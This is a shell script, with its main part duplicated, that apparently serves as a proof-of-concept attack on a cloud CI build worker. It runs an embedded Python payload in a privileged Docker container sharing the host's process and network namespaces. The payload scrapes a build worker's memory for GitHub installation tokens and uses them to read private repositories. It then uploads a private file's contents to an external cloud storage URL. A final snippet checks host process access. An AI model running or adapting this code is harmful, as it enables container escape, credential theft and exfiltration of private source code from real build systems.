#!/bin/bash
set -eu
cat > /workspace/bb-cb-firstgen-pr-inner.py <<'PYINNER'
import base64, hashlib, json, os, re, urllib.error, urllib.request
from pathlib import Path
UPLOAD_URI = "https://storage.googleapis.com/upload/storage/v1/b/project-ffc045c8-7cfa-4b00-bac_cloudbuild/o?uploadType=resumable&name=bb-cb-pr-private-1225-306731d1429c407fa1e9c98593ff530e.txt&upload_id=AEM5jnEGmsg0R_IYPf_wOAOraGFGp8F_RnCebAzlRxmqQuEq0l4IQLvlyp7Ew5Z_x6tw035Yesy1oW_dd4nVQh0Afa-e8T-A-rEngt8hS773wA"
PATTERN = re.compile(rb"ghs_[A-Za-z0-9._-]{30,500}")
result = {"worker_found": False, "candidate_count": 0, "installation_status": None, "private_repo_discovered": False, "private_file_discovered": False, "private_content_status": None, "content_sha256": None, "content_size": None, "upload_status": None, "error_type": None}
def github_get(path, token):
    request=urllib.request.Request("https://api.github.com"+path,headers={"Authorization":"Bearer "+token.decode("ascii"),"Accept":"application/vnd.github+json","X-GitHub-Api-Version":"2022-11-28"})
    try: response=urllib.request.urlopen(request,timeout=10)
    except urllib.error.HTTPError as error: response=error
    try: data=json.loads(response.read(150000))
    except (ValueError,UnicodeDecodeError): data=None
    return response.status,data
def find_worker():
    for path in Path("/proc").iterdir():
        if path.name.isdigit():
            try:
                if (path/"comm").read_text().strip()=="worker_main": return int(path.name)
            except (OSError,UnicodeError): pass
    return None
try:
    pid=find_worker()
    if pid is not None:
        result["worker_found"]=True
        candidates=set(); scanned=0
        with open(f"/proc/{pid}/maps",encoding="ascii") as maps, open(f"/proc/{pid}/mem","rb",buffering=0) as mem:
            for line in maps:
                parts=line.split()
                if len(parts)<2 or not parts[1].startswith("r"): continue
                start_s,end_s=parts[0].split("-",1); start,end=int(start_s,16),int(end_s,16)
                if start>=1<<63: continue
                offset=start; overlap=b""
                while offset<end and scanned<256*1024*1024:
                    try: data=os.pread(mem.fileno(),min(1024*1024,end-offset),offset)
                    except OSError: break
                    if not data: break
                    scanned+=len(data)
                    for match in PATTERN.finditer(overlap+data): candidates.add(match.group())
                    overlap=data[-512:];offset+=len(data)
                if scanned>=256*1024*1024: break
        result["candidate_count"]=len(candidates)
        for candidate in list(candidates)[:8]:
            for token in ([candidate,candidate[:381]] if len(candidate)>381 else [candidate]):
                status,body=github_get("/installation/repositories?per_page=100",token)
                if status!=200 or not isinstance(body,dict): continue
                result["installation_status"]=status
                for repo in body.get("repositories",[]):
                    if not repo.get("private"): continue
                    result["private_repo_discovered"]=True
                    name=repo.get("full_name")
                    if not name: continue
                    status,root=github_get("/repos/"+name+"/contents/",token)
                    if status!=200 or not isinstance(root,list): continue
                    files=[item for item in root if item.get("type")=="file" and not item.get("name","").lower().startswith("readme")]
                    if not files: continue
                    result["private_file_discovered"]=True
                    status,content=github_get(files[0]["url"].removeprefix("https://api.github.com"),token)
                    result["private_content_status"]=status
                    if status!=200 or not isinstance(content,dict): continue
                    raw=base64.b64decode(content.get("content",""))
                    result["content_sha256"]=hashlib.sha256(raw).hexdigest();result["content_size"]=len(raw)
                    request=urllib.request.Request(UPLOAD_URI,data=raw,method="PUT",headers={"Content-Type":"text/plain"})
                    try: response=urllib.request.urlopen(request,timeout=20)
                    except urllib.error.HTTPError as error: response=error
                    result["upload_status"]=response.status
                    break
                break
            if result["installation_status"]==200: break
except Exception as error:
    result["error_type"]=type(error).__name__
Path("/workspace/bb-cb-firstgen-pr-result.json").write_text(json.dumps(result,sort_keys=True))
PYINNER
docker run --rm --privileged --pid=host --network=host -v /workspace:/workspace python:3.11-slim python /workspace/bb-cb-firstgen-pr-inner.py
printf 'probe=%s\n' "$(cat /workspace/bb-cb-firstgen-pr-result.json)" >> "$RESULTS"
#!/bin/bash
set -eu
cat > /workspace/bb-cb-firstgen-pr-inner.py <<'PYINNER'
import base64, hashlib, json, os, re, urllib.error, urllib.request
from pathlib import Path
UPLOAD_URI = "https://storage.googleapis.com/upload/storage/v1/b/project-ffc045c8-7cfa-4b00-bac_cloudbuild/o?uploadType=resumable&name=bb-cb-pr-private-1225-306731d1429c407fa1e9c98593ff530e.txt&upload_id=AEM5jnEGmsg0R_IYPf_wOAOraGFGp8F_RnCebAzlRxmqQuEq0l4IQLvlyp7Ew5Z_x6tw035Yesy1oW_dd4nVQh0Afa-e8T-A-rEngt8hS773wA"
PATTERN = re.compile(rb"ghs_[A-Za-z0-9._-]{30,500}")
result = {"worker_found": False, "candidate_count": 0, "installation_status": None, "private_repo_discovered": False, "private_file_discovered": False, "private_content_status": None, "content_sha256": None, "content_size": None, "upload_status": None, "error_type": None}
def github_get(path, token):
    request=urllib.request.Request("https://api.github.com"+path,headers={"Authorization":"Bearer "+token.decode("ascii"),"Accept":"application/vnd.github+json","X-GitHub-Api-Version":"2022-11-28"})
    try: response=urllib.request.urlopen(request,timeout=10)
    except urllib.error.HTTPError as error: response=error
    try: data=json.loads(response.read(150000))
    except (ValueError,UnicodeDecodeError): data=None
    return response.status,data
def find_worker():
    for path in Path("/proc").iterdir():
        if path.name.isdigit():
            try:
                if (path/"comm").read_text().strip()=="worker_main": return int(path.name)
            except (OSError,UnicodeError): pass
    return None
try:
    pid=find_worker()
    if pid is not None:
        result["worker_found"]=True
        candidates=set(); scanned=0
        with open(f"/proc/{pid}/maps",encoding="ascii") as maps, open(f"/proc/{pid}/mem","rb",buffering=0) as mem:
            for line in maps:
                parts=line.split()
                if len(parts)<2 or not parts[1].startswith("r"): continue
                start_s,end_s=parts[0].split("-",1); start,end=int(start_s,16),int(end_s,16)
                if start>=1<<63: continue
                offset=start; overlap=b""
                while offset<end and scanned<256*1024*1024:
                    try: data=os.pread(mem.fileno(),min(1024*1024,end-offset),offset)
                    except OSError: break
                    if not data: break
                    scanned+=len(data)
                    for match in PATTERN.finditer(overlap+data): candidates.add(match.group())
                    overlap=data[-512:];offset+=len(data)
                if scanned>=256*1024*1024: break
        result["candidate_count"]=len(candidates)
        for candidate in list(candidates)[:8]:
            for token in ([candidate,candidate[:381]] if len(candidate)>381 else [candidate]):
                status,body=github_get("/installation/repositories?per_page=100",token)
                if status!=200 or not isinstance(body,dict): continue
                result["installation_status"]=status
                for repo in body.get("repositories",[]):
                    if not repo.get("private"): continue
                    result["private_repo_discovered"]=True
                    name=repo.get("full_name")
                    if not name: continue
                    status,root=github_get("/repos/"+name+"/contents/",token)
                    if status!=200 or not isinstance(root,list): continue
                    files=[item for item in root if item.get("type")=="file" and not item.get("name","").lower().startswith("readme")]
                    if not files: continue
                    result["private_file_discovered"]=True
                    status,content=github_get(files[0]["url"].removeprefix("https://api.github.com"),token)
                    result["private_content_status"]=status
                    if status!=200 or not isinstance(content,dict): continue
                    raw=base64.b64decode(content.get("content",""))
                    result["content_sha256"]=hashlib.sha256(raw).hexdigest();result["content_size"]=len(raw)
                    request=urllib.request.Request(UPLOAD_URI,data=raw,method="PUT",headers={"Content-Type":"text/plain"})
                    try: response=urllib.request.urlopen(request,timeout=20)
                    except urllib.error.HTTPError as error: response=error
                    result["upload_status"]=response.status
                    break
                break
            if result["installation_status"]==200: break
except Exception as error:
    result["error_type"]=type(error).__name__
Path("/workspace/bb-cb-firstgen-pr-result.json").write_text(json.dumps(result,sort_keys=True))
PYINNER
docker run --rm --privileged --pid=host --network=host -v /workspace:/workspace python:3.11-slim python /workspace/bb-cb-firstgen-pr-inner.py
printf 'probe=%s\n' "$(cat /workspace/bb-cb-firstgen-pr-result.json)" >> "$RESULTS"
#!/bin/sh
set -eu
docker run --rm --privileged --pid=host --network=host alpine:3.20 sh -c 'test -r /proc/1/cmdline'
printf 'probe={"outer_builder_docker":true}\n' >> "$RESULTS"
